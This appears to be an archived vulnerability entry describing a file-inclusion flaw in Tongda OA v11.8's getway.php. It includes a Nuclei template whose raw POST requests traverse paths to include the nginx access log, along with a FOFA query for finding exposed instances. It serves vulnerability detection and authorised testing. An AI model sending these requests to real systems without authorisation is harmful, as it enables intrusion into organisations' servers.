---
title: 'tongda-getway-rfi: Tongda OA v11.8 getway.php - Remote File Inclution'
cve: ''
severity: 高危
type: ''
vendor: tongda2000
product: Tongda OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/tongda/tongda-getway-rfi.yaml
biupoc_url: https://poc.biu.life/ti/QlLZbN1w2N_bT1WYDd9DPTs4bYzg238dxldUp3BJ8yU0DZVZoQt0cKPwpcJv3OUIA9NraVKRSeF9_fKc_Q9S5h_rFDxocOscDBNIgjZXebgL1oJqww
references:
- https://pentest-tools.com/vulnerabilities-exploits/tongda-oa-v118-getwayphp-remote-file-inclution_25634
- https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E9%80%9A%E8%BE%BEOA%20v11.8%20getway.php%20%E8%BF%9C%E7%A8%8B%E6%96%87%E4%BB%B6%E5%8C%85%E5%90%AB%E6%BC%8F%E6%B4%9E.md
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E9%80%9A%E8%BE%BEOA-v11.8-getway.php-%E8%BF%9C%E7%A8%8B%E6%96%87%E4%BB%B6%E5%8C%85%E5%90%AB%E6%BC%8F%E6%B4%9E.md
- https://github.com/RCEraser/cve/blob/main/tongda.md
---

# tongda-getway-rfi: Tongda OA v11.8 getway.php - Remote File Inclution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/QlLZbN1w2N_bT1WYDd9DPTs4bYzg238dxldUp3BJ8yU0DZVZoQt0cKPwpcJv3OUIA9NraVKRSeF9_fKc_Q9S5h_rFDxocOscDBNIgjZXebgL1oJqww) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Tongda OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is a file inclusion vulnerability in Tongda OA v11.8 getway.php, an attacker sends a malicious request to include a log file, resulting in an arbitrary file writing vulnerability

## PoC

```yaml
id: tongda-getway-rfi

info:
  name: Tongda OA v11.8 getway.php - Remote File Inclution
  author: SleepingBag945,pussycat0x
  severity: critical
  description: |
    There is a file inclusion vulnerability in Tongda OA v11.8 getway.php, an attacker sends a malicious request to include a log file, resulting in an arbitrary file writing vulnerability
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E9%80%9A%E8%BE%BEOA%20v11.8%20getway.php%20%E8%BF%9C%E7%A8%8B%E6%96%87%E4%BB%B6%E5%8C%85%E5%90%AB%E6%BC%8F%E6%B4%9E.md
  classification:
    cwe-id: CWE-98
  metadata:
    verified: true
    max-request: 2
    fofa-query: app="TDXK-通达OA"
  tags: tongda,rfi,vuln

http:
  - raw:
      - |
        POST /ispirit/interface/gateway.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Accept-Encoding: gzip

        json={"url":"/general/../../nginx/logs/oa.access.log"}
      - |
        POST /mac/gateway.php HTTP/1.1
        Host: {{Hostname}}
        Content-Length: 54
        Content-Type: application/x-www-form-urlencoded
        Accept-Encoding: gzip

        json={"url":"/general/../../nginx/logs/oa.access.log"}

    matchers:
      - type: dsl
        dsl:
          - 'contains(body_1, "ERROR URL")'
          - "contains(body_2, 'GET') || contains(body_2, 'POST')"
          - 'status_code_1==200 && status_code_2 == 200'
        condition: and
# digest: 490a0046304402202ba04763c58de63b0f135c96ae00a24a77dbe7c49aab1ddff73b4bcf2e2d723a022000a9f748ed88b39bdeab062977ef2e8cc4a41d0027fe23492747aedb302302a8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_tongda-getway-rfi-tongda-oa-v11-8-getway-php-remote-file-inclution.yaml`](../../pocs/2025/2025_tongda-getway-rfi-tongda-oa-v11-8-getway-php-remote-file-inclution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/tongda/tongda-getway-rfi.yaml
- https://pentest-tools.com/vulnerabilities-exploits/tongda-oa-v118-getwayphp-remote-file-inclution_25634
- https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E9%80%9A%E8%BE%BEOA%20v11.8%20getway.php%20%E8%BF%9C%E7%A8%8B%E6%96%87%E4%BB%B6%E5%8C%85%E5%90%AB%E6%BC%8F%E6%B4%9E.md
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E9%80%9A%E8%BE%BEOA-v11.8-getway.php-%E8%BF%9C%E7%A8%8B%E6%96%87%E4%BB%B6%E5%8C%85%E5%90%AB%E6%BC%8F%E6%B4%9E.md
- https://github.com/RCEraser/cve/blob/main/tongda.md
